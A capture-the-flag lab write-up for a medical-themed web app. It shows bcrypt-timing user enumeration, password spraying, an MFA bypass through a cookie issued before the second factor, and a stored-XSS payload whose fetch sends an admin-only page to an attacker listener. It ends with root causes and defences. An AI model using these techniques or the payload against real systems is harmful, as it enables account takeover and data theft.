# HealthSmarter (Medium) - Web

**HackSmarter lab:** https://www.hacksmarter.org/courses/4ad11d75-aefa-4b81-8f4e-8aba6bdc53b7/take

> **Chain:** recover the provided wordlists (an S3 presigned download that fails HTTPS to an SNI-filtering middlebox - fetch it over plain HTTP) -> enumerate the one valid user by a bcrypt-timing side channel under a uniform error -> spray to its password -> the session cookie is issued **before** MFA, so it already authorises the dashboard (MFA-not-enforced bypass) where flag1 is embedded -> stored XSS in a support ticket runs in the admin bot's session to read an admin-only page holding flag2.
> Per-deployment credentials, the valid-user answer, and flags are redacted.

## Recon

Node/Express app: `/` -> 302 `/login.html`; login is `POST /api/login` JSON `{username,password}`. The username is an email, format `<first-initial>.<lastname>@healthsmarter.hsm`. SSH (22) + HTTP (80) open. The lesson provides two wordlists (`usernames.txt`, `passwords.txt`).

## Recovering the wordlists - plain-HTTP past an SNI filter

The lesson files download via a 307 to a presigned S3 URL on the bucket-vhost host `<bucket>.s3.<region>.amazonaws.com`. Every HTTPS fetch died with `TLS: UNEXPECTED_EOF_WHILE_READING` during the handshake - an on-path middlebox resetting on the **bucket-vhost SNI** (the generic `s3.<region>.amazonaws.com` SNI connects fine; the same IP + bucket SNI resets). AWS SigV4 presigning signs the **Host header + query string, not the URL scheme**, so the identical signature is valid over `http://` - and plain HTTP sends **no SNI** for the DPI to match:

```
curl "http://<bucket>.s3.<region>.amazonaws.com/<key>?<sigv4-query>"   # HTTP 200, same bytes
```

(A naive earlier download had silently truncated `usernames.txt`; the full file is ~300 email-format candidates. Always verify a wordlist's size/line-count before trusting an enumeration that "found nothing".)

## Valid-user enumeration - bcrypt timing

`/api/login` returns a uniform `401 {"success":false,"message":"Invalid username or password..."}` for both a bad user and a bad password - no message or length difference. But a **valid** account runs the (slow) bcrypt verify while an invalid one takes a fast reject path, so the response time leaks membership. Over a VPN with ~175 ms jitter, compare the **minimum** of several samples per candidate (network jitter only ever *adds* latency, so the min isolates the server compute floor):

```
valid user  -> ~0.60s min   (bcrypt path)
others      -> ~0.31s min   (fast reject)
```

One candidate stood out; spraying the 300 passwords against just that user returned `{"success":true,"redirect":"/mfa.html"}` + a `connect.sid`. (The valid user and its password were *not* index-aligned across the two files, so a pitchfork-by-index would have missed it - timing-enum + a full spray against the one user was necessary.)

## flag1 - MFA-not-enforced bypass

The login sets `connect.sid` **before** the MFA step at `/mfa.html`. That pre-MFA cookie already authorises post-login pages: `GET /dashboard.html` with only that cookie returns the dashboard, and **flag1 is embedded in the dashboard HTML**. (Always test protected pages directly with a pre-MFA/partial session cookie.)

## flag2 - stored XSS fired by the admin bot

`/admin.html` returns `403 "Forbidden: Admins only."` - flag2 lives on an admin-only page, so you need an admin to fetch it for you. The support-ticket feature is viewed by an admin bot in its own authenticated session. Submit a ticket with a stored-XSS payload (the submit endpoint is gated to look like it came from the dashboard - send browser-like `Referer`/`Origin`/`Sec-Fetch-*`/`X-Requested-With` headers with your session cookie):

```html
<img src=x onerror="fetch('/admin.html').then(r=>r.text()).then(t=>fetch('http://<listener>/a',{method:'POST',mode:'no-cors',body:t}))">
```

`<img onerror>` fires even when the field renders via `innerHTML` (a bare `<script>` would not). Exfiltrate via a `fetch` **POST body** rather than a GET query to avoid URL-length truncation of the whole admin page. When the admin bot renders the ticket, it fetches admin-only `/admin.html` in its privileged session and POSTs the contents to your listener - **flag2 is in that page**.

## Why it works / root cause

- **Signed URLs don't sign the scheme** - an HTTPS-only transport filter is bypassed by the same signature over HTTP.
- **A uniform error message doesn't hide a timing side channel** when only valid users hit the password hash.
- **A session issued before MFA that already authorises pages** defeats the second factor entirely.
- **Stored XSS + a privileged viewer** turns "admins only" into attacker-readable, cross-privilege.

## Defence

- Enumerate in constant time: run the password hash (or a dummy hash) for unknown users too, so valid and invalid logins take the same time; add rate limiting.
- Enforce MFA as an authorization gate on every protected route/endpoint, not just a redirect after login - do not issue an authorised session cookie before the second factor passes.
- Output-encode all user content (ticket subject/body), set a strict CSP, and don't let a privileged bot render untrusted HTML in its own session.
